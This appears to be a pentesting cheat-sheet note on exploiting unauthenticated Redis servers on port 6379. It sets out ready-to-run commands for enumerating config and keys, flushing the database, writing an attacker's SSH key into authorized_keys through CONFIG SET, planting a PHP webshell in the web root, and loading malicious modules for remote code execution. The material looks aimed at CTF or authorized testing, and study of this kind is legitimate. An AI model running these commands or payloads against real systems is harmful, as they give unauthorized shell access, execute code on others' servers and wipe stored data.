---
tags: [service]
---
# 6379 - Redis

> In-memory key/value store. Frequently **unauthenticated**, and that alone can be turned into RCE, file write,
> or SSH-key injection.
> Related: [[Service Enumeration Methodology]] · [[22 - SSH]] · [[Reverse and Bind Shells]]

## What it is
A fast data store used for caching/sessions. Historically ships with **no authentication** bound to all
interfaces — if you can reach 6379, you're often already "in" as the redis user.

## Connect and confirm access
```bash
nmap -p6379 -sV --script redis-info $IP
redis-cli -h $IP
> INFO                 # version, OS, config, connected clients
> CONFIG GET *         # dump config — dir, dbfilename, requirepass
> KEYS *               # all keys; GET <key> — sometimes creds/sessions live here
```
If it asks for auth, try common passwords or ones found elsewhere: `redis-cli -h $IP -a <pass>`.

## Exploit 1 — write an SSH key (clean foothold)
If the redis user can write to a home `.ssh` dir:
```bash
(echo -e "\n\n"; cat id_rsa.pub; echo -e "\n\n") > key.txt
redis-cli -h $IP flushall
cat key.txt | redis-cli -h $IP -x set sshkey
redis-cli -h $IP config set dir /var/lib/redis/.ssh   # or /home/<user>/.ssh, /root/.ssh
redis-cli -h $IP config set dbfilename authorized_keys
redis-cli -h $IP save
ssh -i id_rsa redis@$IP        # → [[22 - SSH]]
```
The trick: Redis persists its DB to a file you control the path/name of, so you make it write your key into
`authorized_keys`.

## Exploit 2 — write a webshell
If Redis and a web server share a writable directory:
```bash
redis-cli -h $IP config set dir /var/www/html
redis-cli -h $IP config set dbfilename shell.php
redis-cli -h $IP set x '<?php system($_GET["c"]); ?>'
redis-cli -h $IP save          # then browse /shell.php?c=id
```
→ [[File Upload Attacks]]

## Exploit 3 — module load RCE (Redis ≥ 4/5)
Load a malicious module for direct command execution: the public `RedisModules-ExecuteCommand` / `redis-rogue-server`
PoCs. `searchsploit redis`. Reliable when the SSH/webshell paths aren't writable.

## Pitfalls
- Protected-mode / bind may limit you to localhost — reachable only after a pivot or SSRF.
- You need to know a writable path for the key/webshell tricks; `CONFIG GET dir` shows the current one.
- Don't `flushall` on anything you might need to read first — `KEYS *` and dump values before destroying data.
